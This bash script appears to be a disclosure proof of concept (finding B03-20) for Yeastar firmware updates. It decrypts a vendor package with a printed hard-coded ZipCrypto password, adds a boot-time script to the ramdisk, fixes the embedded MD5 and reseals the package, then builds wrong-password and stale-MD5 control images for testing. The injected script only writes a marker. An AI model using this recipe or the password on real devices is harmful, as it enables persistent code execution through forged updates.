#!/bin/bash
# B03-20 PoC, step 1: build the attacker-repacked update packages (host side, no device needed).
#   usage: make_poc.sh <work_dir> <vendor.bin>
# <work_dir> receives: images/official.bin (copy of the vendor file), images/poc.bin (repacked with the
# hard-coded password, ramdisk carries an extra boot script), images/poc_wrongpw.bin (same content,
# sealed with another password) and images/poc_stalemd5.bin (modified ramdisk, vendor firmware_info).
# Needs e2fsprogs debugfs and python3 only.
set -euo pipefail
W="$1/build"; FW="$2"; S="$(cd "$(dirname "$0")" && pwd)"
mkdir -p "$W"
PW=qazxcvvfrewsd321            # /bin/firmware_detect: ysunzip -q -P <password>
mkdir -p "$W/images" "$W/poc" "$W/poc_marker"; rm -rf "$W"/images/* "$W"/poc/*

echo "## vendor package: $(basename "$FW")"
echo "## sha256:         $(sha256sum "$FW" | cut -d' ' -f1)"
/bin/cp -f "$FW" "$W/images/official.bin"

echo "## 1. decrypt the vendor package (ZipCrypto, hard-coded password) and split the uImage"
python3 -I "$S/repack.py" unpack "$FW" "$PW" "$W/poc/vendor"

echo "## 2. add two files to the ext2 ramdisk inside the uImage (debugfs, in place, same size)"
cat > "$W/poc_marker/S99zz_b0320_poc" <<'MK'
#!/bin/sh
# B03-20 PoC marker - this file is not part of any Yeastar release. It lives in the ext2 ramdisk
# that the vendor updater flashes to /dev/mtd0 and runs at every boot (rcS -> /etc/rcS.d/S??*).
echo "B03-20 POC: attacker code executed at boot as $(id)" >> /var/log/b03_20_poc.log
touch /persistent/b03_20_poc_ran
MK
cat > "$W/poc_marker/b03_20_poc_marker" <<'MK'
B03-20 PoC: this rootfs was repacked by the PoC and accepted with the hard-coded ZipCrypto password.
MK
python3 -I - "$W/poc/vendor/files/firmware/firmware.ext2" "$W/poc/ramdisk_vendor.ext2" <<'PY'
import sys, zlib
from pathlib import Path
sys.path.insert(0, str(Path(sys.argv[2]).parent.parent / 'poc'))
d = Path(sys.argv[1]).read_bytes()
size = int.from_bytes(d[12:16], 'big')
p = d[64:64 + size]
lens, off = [], 0
while True:
    v = int.from_bytes(p[off:off + 4], 'big'); off += 4
    if v == 0: break
    lens.append(v)
klen = lens[0]
koff = off + klen + (-(off + klen) % 4)
Path(sys.argv[2]).write_bytes(zlib.decompress(p[koff:koff + lens[1]], 31))
print(f"   uImage parts: kernel gz {klen} bytes, ramdisk gz {lens[1]} bytes")
PY
/bin/cp -f "$W/poc/ramdisk_vendor.ext2" "$W/poc/ramdisk_poc.ext2"
debugfs -w -R "write $W/poc_marker/S99zz_b0320_poc /etc/rcS.d/S99zz_b0320_poc" "$W/poc/ramdisk_poc.ext2" 2>&1 | grep -v -E '^debugfs [0-9.]+|^$' || true
debugfs -w -R "sif /etc/rcS.d/S99zz_b0320_poc mode 0100755" "$W/poc/ramdisk_poc.ext2" 2>&1 | grep -v -E '^debugfs [0-9.]+|^$' || true
debugfs -w -R "write $W/poc_marker/b03_20_poc_marker /etc/b03_20_poc_marker" "$W/poc/ramdisk_poc.ext2" 2>&1 | grep -v -E '^debugfs [0-9.]+|^$' || true
echo "##    vendor ramdisk sha256: $(sha256sum "$W/poc/ramdisk_vendor.ext2" | cut -d' ' -f1)"
echo "##    PoC    ramdisk sha256: $(sha256sum "$W/poc/ramdisk_poc.ext2" | cut -d' ' -f1)"
echo "##    files only in the PoC ramdisk:"
debugfs -R "ls -l /etc/rcS.d" "$W/poc/ramdisk_poc.ext2" 2>/dev/null | tr -s ' ' '\n' | grep -n 'zz_b0320_poc' || true

echo "## 3. rebuild the uImage (kernel part untouched, new ramdisk, CRCs recomputed by the attacker)"
python3 -I "$S/repack.py" tamper "$W/poc/vendor/files/firmware/firmware.ext2" "$W/poc/ramdisk_poc.ext2" "$W/poc/firmware.ext2"

echo "## 4. assemble the package: vendor firmware_update + vendor tgz files + attacker firmware_info"
mkdir -p "$W/poc/files" && /bin/cp -a "$W/poc/vendor/files/firmware" "$W/poc/files"
/bin/cp -f "$W/poc/firmware.ext2" "$W/poc/files/firmware/firmware.ext2"
NEWMD5=$(md5sum "$W/poc/files/firmware/firmware.ext2" | cut -d' ' -f1)
python3 -I "$S/repack.py" info decode "$W/poc/vendor/files/firmware/firmware_info" > "$W/poc/firmware_info.vendor.txt"
sed "s/^kernel_md5=.*/kernel_md5=$NEWMD5/" "$W/poc/firmware_info.vendor.txt" > "$W/poc/firmware_info.poc.txt"
echo "##    firmware_info change (the MD5 is the only integrity value, and it travels inside the package):"
diff "$W/poc/firmware_info.vendor.txt" "$W/poc/firmware_info.poc.txt" || true
python3 -I "$S/repack.py" info encode "$W/poc/firmware_info.poc.txt" > "$W/poc/files/firmware/firmware_info"

echo "## 5. seal: images/poc.bin (hard-coded password)"
python3 -I "$S/repack.py" seal "$W/poc/files" "$PW" "$W/images/poc.bin"
echo "## 6. control: images/poc_wrongpw.bin (identical content, sealed with 'B03-20-not-the-password')"
python3 -I "$S/repack.py" seal "$W/poc/files" "B03-20-not-the-password" "$W/images/poc_wrongpw.bin"
echo "## 7. control: images/poc_stalemd5.bin (modified ramdisk, but the vendor firmware_info kept)"
/bin/cp -f "$W/poc/vendor/files/firmware/firmware_info" "$W/poc/files/firmware/firmware_info"
python3 -I "$S/repack.py" seal "$W/poc/files" "$PW" "$W/images/poc_stalemd5.bin"
echo "## images (sha256 | size | name):"
for n in official poc poc_wrongpw poc_stalemd5; do
  echo "##   $(sha256sum "$W/images/$n.bin" | cut -c1-64)  $(stat -c %s "$W/images/$n.bin")  $n.bin"
done
# what jail_build.sh / jail_run.sh (poc/emu) need next to the build directory
mkdir -p "$1/images" "$1/rootfs" && /bin/cp -f "$W"/images/*.bin "$1/images/"
debugfs -R "rdump / $1/rootfs" "$W/poc/ramdisk_vendor.ext2" >/dev/null 2>&1 || true
echo "## next: bash poc/emu/jail_build.sh $1 && bash poc/emu/jail_run.sh $1 poc"
echo "## built"
